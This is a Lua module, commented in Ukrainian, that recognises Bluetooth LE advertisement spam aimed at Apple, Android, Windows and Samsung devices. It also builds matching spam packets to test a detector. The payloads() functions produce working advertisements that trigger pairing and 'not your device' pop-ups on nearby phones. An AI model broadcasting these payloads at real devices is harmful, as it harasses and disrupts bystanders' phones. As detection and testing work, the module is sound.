-- Відбитки BLE-спаму: match(parsed) каже, чи реклама схожа на спам сполучення й від кого; payloads() будує такі самі
-- пакети для генератора (перевірка детектора). Генератор крутить MAC сам (ядро), тут — лише вміст реклами.
-- УВАГА: справжні відбитки викликають спливайки сполучення на телефонах поруч — лише контрольований тест.
local M = {}

local function bytes(t)
  local o = {}
  for i, v in ipairs(t) do o[i] = string.char(v) end
  return table.concat(o)
end

-- AD-структура «дані виробника»: [довж][0xFF][company lo][hi] body
local function mfg(company, body)
  return string.char(3 + #body, 0xFF, company & 0xFF, (company >> 8) & 0xFF) .. body
end

-- AD-структура «дані сервісу» (16-біт uuid): [довж][0x16][uuid lo][hi] body
local function sdata(uuid, body)
  return string.char(3 + #body, 0x16, uuid & 0xFF, (uuid >> 8) & 0xFF) .. body
end

local function rnd(n)
  local t = {}
  for i = 1, n do t[i] = math.random(0, 255) end
  return bytes(t)
end

-- ----------------------------------------------------------------- розпізнати

-- action-байти Nearby Action, що дають модалку «це не ваш пристрій»
local NOTMINE = {[0x20] = true, [0x13] = true, [0x01] = true, [0x2B] = true}

-- parsed (modules.adv.parse) -> ключ бренду або nil
function M.match(p)
  local c, m = p.company, p.mfg or ""
  if c == 0x004C and m:byte(1) == 0x0F then                            -- Nearby Action (Sour Apple)
    return NOTMINE[m:byte(4) or -1] and "apple_notmine" or "apple_action"
  end
  if c == 0x004C and m:byte(1) == 0x07 then return "apple_pair" end    -- Proximity Pairing (AirPods popup)
  if c == 0x004C and m:byte(1) == 0x02 and m:byte(2) == 0x15 then return "beacon" end -- iBeacon-флуд
  if p.sdata[0xFE2C] then return "fastpair" end                        -- Google Fast Pair
  if c == 0x0006 and m:byte(1) == 0x03 and m:byte(2) == 0x00 and m:byte(3) == 0x80 then return "swiftpair" end
  if c == 0x0075 and m:byte(1) == 0x01 and m:byte(2) == 0x00 and m:byte(3) == 0x02 then return "samsung" end
  return nil
end

M.BRAND = {
  apple_pair = "Apple pairing prompt",
  apple_action = "Apple action modal",
  apple_notmine = "Apple not your device",
  fastpair = "Android device alert",
  swiftpair = "Windows swift pair",
  samsung = "Samsung BLE spam",
  beacon = "BLE Beacon spam",
}

-- ----------------------------------------------------------------- згенерувати

-- Apple Nearby Action (Sour Apple): тип 0x0F, action-type у байті 4 — різні спливайки
local APPLE_ACTIONS = {0x27, 0x09, 0x02, 0x1E, 0x0B, 0x0D}        -- «action modal»
local APPLE_NOTMINE = {0x20, 0x13, 0x01, 0x2B}                    -- «це не ваш пристрій»
-- Apple Proximity Pairing: 2-байтні моделі навушників
local AIRPODS = {0x0220, 0x0E20, 0x0A20, 0x0F20, 0x0320, 0x1320, 0x1420, 0x0B20}
-- Fast Pair: 3-байтні id моделей (половинка «пристрій поруч»)
local FASTPAIR = {0xCD8256, 0x02AA91, 0x02C95B, 0xF52494, 0x0002F0, 0x92BBBD, 0x821F66, 0x92FE9E}

local function apple_action(t)
  return mfg(0x004C, bytes({0x0F, 0x05, 0xC1, t, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00}) .. rnd(3))
end

local function apple_pair(model)
  return mfg(0x004C, bytes({0x07, 0x19, 0x01, (model >> 8) & 0xFF, model & 0xFF, 0x55}) .. rnd(19))
end

local function fastpair(id)
  return bytes({0x02, 0x01, 0x06}) .. sdata(0xFE2C, bytes({(id >> 16) & 0xFF, (id >> 8) & 0xFF, id & 0xFF})) ..
         sdata(0xFE2C, bytes({0x00, (math.random(0, 255))}))
end

local function swiftpair()
  local name = "nilka-" .. string.format("%04X", math.random(0, 0xFFFF))
  return mfg(0x0006, bytes({0x03, 0x00, 0x80}) .. name)
end

local function samsung()
  return mfg(0x0075, bytes({0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43}) .. rnd(6))
end

-- iBeacon: [4C00][02][15][16-байт UUID][major][minor][txpower] — випадковий UUID щоразу = флуд
local function beacon()
  return mfg(0x004C, bytes({0x02, 0x15}) .. rnd(16) .. rnd(4) .. string.char(0xC5))
end

-- Список реклам для одного чи кількох брендів. brands — множина ключів або nil (усі)
function M.payloads(brands)
  local out = {}
  local function want(k) return not brands or brands[k] end
  if want("apple_pair") then for _, m in ipairs(AIRPODS) do out[#out + 1] = apple_pair(m) end end
  if want("apple_action") then for _, t in ipairs(APPLE_ACTIONS) do out[#out + 1] = apple_action(t) end end
  if want("apple_notmine") then for _, t in ipairs(APPLE_NOTMINE) do out[#out + 1] = apple_action(t) end end
  if want("fastpair") then for _, id in ipairs(FASTPAIR) do out[#out + 1] = fastpair(id) end end
  if want("swiftpair") then for _i = 1, 6 do out[#out + 1] = swiftpair() end end
  if want("samsung") then for _i = 1, 6 do out[#out + 1] = samsung() end end
  if want("beacon") then for _i = 1, 8 do out[#out + 1] = beacon() end end
  return out
end

return M
